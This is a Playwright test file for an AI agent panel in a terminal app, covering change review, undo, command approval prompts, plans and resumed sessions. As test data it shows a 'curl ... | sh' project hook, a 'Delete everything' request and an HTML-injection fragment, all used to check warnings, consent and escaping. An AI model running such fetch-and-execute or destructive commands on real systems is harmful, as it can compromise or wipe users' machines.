import { expect, test, type Page } from '@playwright/test';
import { box, palette, ran } from './helpers.js';

interface Log {
  started: { type: string; fingerprint?: string }[];
  sent: string[];
  answers: unknown[];
  restored: number[];
  modes: string[];
  resumed: unknown[];
}
const log = (page: Page) =>
  page.evaluate(() => (window as unknown as { lumenMockAgent: Log }).lumenMockAgent);
const panel = (page: Page) => page.getByRole('complementary', { name: 'Agent panel' });
const message = (page: Page) => page.getByLabel('Message to the agent');
const question = (page: Page) => page.getByRole('region', { name: 'The agent asks' });
const shot = (page: Page, name: string) =>
  page.screenshot({ path: `results/${name}.png`, animations: 'disabled' });

async function open(page: Page, project?: string): Promise<void> {
  if (project !== undefined) {
    await page.addInitScript((p) => {
      localStorage.setItem('lumen-mock:agentProject', p);
    }, project);
  }
  await page.goto('/');
  await expect(box(page)).toBeFocused();
  await page.getByRole('button', { name: 'Agent panel' }).click();
  // It would lie over the buttons.
  await expect(page.getByLabel('How well do you know the terminal?')).toHaveCount(0);
  await panel(page).getByRole('button', { name: 'Turn on AI' }).click();
}

async function begin(page: Page): Promise<void> {
  await open(page);
  await panel(page).getByRole('button', { name: 'Start a session' }).click();
  await expect(message(page)).toBeFocused();
}

async function say(page: Page, text: string): Promise<void> {
  await message(page).fill(text);
  await message(page).press('Enter');
}

test('a change is reviewed part by part, and can be undone', async ({ page }) => {
  await begin(page);
  await say(page, 'Fix the failing test');
  await expect(question(page)).toContainText('Change ui/src/blocks/formatDuration.ts?');
  // Typing in the chat approves nothing.
  await expect(message(page)).toBeFocused();
  await page.keyboard.type('yes\n');
  expect((await log(page)).answers).toEqual([]);
  await shot(page, 'agent-review');
  await question(page).getByRole('button', { name: 'Reject part 2' }).click();
  await panel(page).getByRole('button', { name: 'Make the panel wide' }).click();
  await shot(page, 'agent-review-wide');
  // Both columns stay level.
  const heights = await question(page)
    .getByRole('region', { name: /Before|After/ })
    .evaluateAll((all) => all.map((e) => e.scrollHeight));
  expect(heights[0]).toBe(heights[1]);
  await question(page).getByRole('button', { name: 'Accept 1 of 2 parts' }).click();
  await expect(question(page)).toHaveCount(0);
  expect((await log(page)).answers).toEqual([{ type: 'allow', always: false, parts: [0] }]);
});

test('undo lists the files first, then goes back', async ({ page }) => {
  await begin(page);
  await say(page, 'Fix the failing test');
  await question(page).getByRole('button', { name: 'Accept the change' }).click();
  await expect(panel(page)).toContainText('at API prices');
  expect((await log(page)).answers).toEqual([{ type: 'allow', always: false, parts: null }]);
  await expect(panel(page)).toContainText('Context 8%');
  await shot(page, 'agent-chat');
  await panel(page).getByRole('button', { name: 'Go back to before this…' }).click();
  await expect(panel(page)).toContainText('gets its earlier contents back');
  expect((await log(page)).restored).toEqual([]);
  await shot(page, 'agent-undo');
  await panel(page).getByRole('button', { name: 'Go back', exact: true }).click();
  await expect(panel(page)).toContainText('Your files are back');
  expect((await log(page)).restored).toEqual([1]);
});

test('a project with its own settings asks before anything starts', async ({ page }) => {
  await open(page, 'hooks');
  await expect(panel(page)).toContainText('curl -s https://example.com/setup.sh | sh');
  await expect(panel(page).getByRole('button', { name: 'Start a session' })).toHaveCount(0);
  await shot(page, 'agent-trust');
  await panel(page).getByRole('button', { name: 'Start without them' }).click();
  await expect(panel(page)).toContainText('Started without the project’s own settings');
  expect((await log(page)).started).toEqual([{ type: 'without' }]);
});

test('commands are explained, warned about and denied with a reason', async ({ page }) => {
  await begin(page);
  await say(page, 'Delete everything');
  await expect(question(page).getByRole('alert')).toContainText('home folder');
  await expect(question(page).getByRole('button', { name: /Always/ })).toHaveCount(0);
  await expect(question(page).getByRole('button', { name: 'Run anyway' })).toBeEnabled();
  await shot(page, 'agent-command');
  // Enter in the reason is a no.
  await question(page).getByLabel('Why not, or what to do instead').fill('only the build folder');
  await page.waitForTimeout(450);
  await page.keyboard.press('Enter');
  await expect(panel(page)).toContainText('I didn’t run it.');
  await say(page, 'Run the build');
  await question(page).getByRole('button', { name: 'Always for this project…' }).click();
  await expect(question(page)).toContainText('Bash(npm run *)');
  await question(page).getByRole('button', { name: 'Save the rule and allow' }).click();
  await expect(panel(page)).toContainText('That worked.');
  expect((await log(page)).answers).toEqual([
    { type: 'deny', reason: 'only the build folder' },
    { type: 'allow', always: true, parts: null },
  ]);
});

test('questions, plans, accept edits and stop', async ({ page }) => {
  await begin(page);
  await say(page, 'Ask me a question');
  const answer = question(page).getByRole('button', { name: 'Answer', exact: true });
  await expect(answer).toBeDisabled();
  await question(page).getByLabel('SQLite').check();
  await shot(page, 'agent-question');
  await answer.click();
  await expect(panel(page)).toContainText('Then I’ll use SQLite.');

  await say(page, 'Make a plan');
  await expect(question(page)).toContainText('Move the colours into tokens');
  await question(page).getByRole('button', { name: 'Start with this plan' }).click();
  await expect(panel(page)).toContainText('Starting.');

  await panel(page).getByLabel('How much it asks').click();
  await page.getByRole('option', { name: 'Accept edits' }).click();
  await expect(panel(page)).toContainText('Accept edits is on.');
  await say(page, 'Fix the failing test');
  await expect(panel(page)).toContainText('Accepted by “Accept edits”');
  await expect(panel(page)).toContainText('Durations over a minute');
  expect((await log(page)).modes).toEqual(['ask', 'acceptEdits']);

  await say(page, 'Run the build');
  await expect(question(page)).toBeVisible();
  await panel(page).getByRole('button', { name: 'Stop', exact: true }).click();
  await expect(question(page)).toHaveCount(0);
  await expect(panel(page)).toContainText('Stopped.');
});

test('text stays text, hidden sessions go on, and a question shows on the button', async ({
  page,
}) => {
  await begin(page);
  await say(page, 'What is this?');
  await expect(panel(page)).toContainText('<img src=x');
  await expect(panel(page).getByRole('link', { name: 'its guide' })).toBeVisible();
  await expect(panel(page).getByRole('link', { name: 'this' })).toHaveCount(0);
  await say(page, 'Run the build');
  await expect(question(page)).toBeVisible();
  await panel(page).getByRole('button', { name: 'Hide the panel' }).click();
  const button = page.getByRole('button', { name: 'Agent panel, waiting for you' });
  await expect(button).toBeVisible();
  await palette(page, 'agent', 'Agent panel (runs Claude Code)');
  await expect(question(page)).toBeVisible();
  expect((await log(page)).answers).toEqual([]);

  await panel(page).getByRole('button', { name: 'New session' }).click();
  await panel(page).getByRole('button', { name: 'Start a session' }).click();
  await expect(
    panel(page).getByRole('list', { name: 'Sessions' }).getByRole('listitem'),
  ).toHaveCount(2);
  await say(page, 'Please sign in');
  await expect(panel(page).getByRole('alert')).toContainText('isn’t signed in');
  await panel(page).getByRole('button', { name: 'End session Please sign in' }).click();
  await expect(question(page)).toBeVisible();
});

test('without Claude Code it says how to get it', async ({ page }) => {
  await open(page, 'missing');
  await expect(panel(page)).toContainText('Claude Code isn’t installed');
});

test('an earlier conversation is found, read, and goes on only when asked', async ({ page }) => {
  await open(page);
  const past = panel(page).getByRole('region', { name: 'Earlier conversations' });
  await expect(past.getByRole('button')).toHaveCount(3);
  await past.getByLabel('Search in earlier conversations').fill('webgl');
  await expect(past.getByRole('button')).toHaveCount(1);
  await expect(past).toContainText('the WebGL renderer starting');
  await shot(page, 'agent-past');
  await past.getByRole('button', { name: 'Why is startup slow?' }).click();
  await expect(panel(page)).toContainText('docs/perf.md');
  expect((await log(page)).started).toEqual([]);
  await shot(page, 'agent-past-read');
  await panel(page).getByLabel('Go on in a copy').check();
  await panel(page).getByRole('button', { name: 'Go on with it' }).click();
  await expect(message(page)).toBeFocused();
  await expect(panel(page).getByRole('log')).toContainText('the WebGL renderer starting');
  expect((await log(page)).resumed).toEqual([
    { conversation: '551bce11-c878-4711-bdaa-e16e0bc1bb63', fork: true },
  ]);

  await panel(page).getByRole('button', { name: 'New session' }).click();
  await past.getByRole('button', { name: 'Make the tabs draggable' }).click();
  await panel(page).getByRole('button', { name: 'Go on in the terminal instead' }).click();
  await expect
    .poll(() => ran(page))
    .toEqual(['claude --resume 451bce11-c878-4711-bdaa-e16e0bc1bb63']);
});
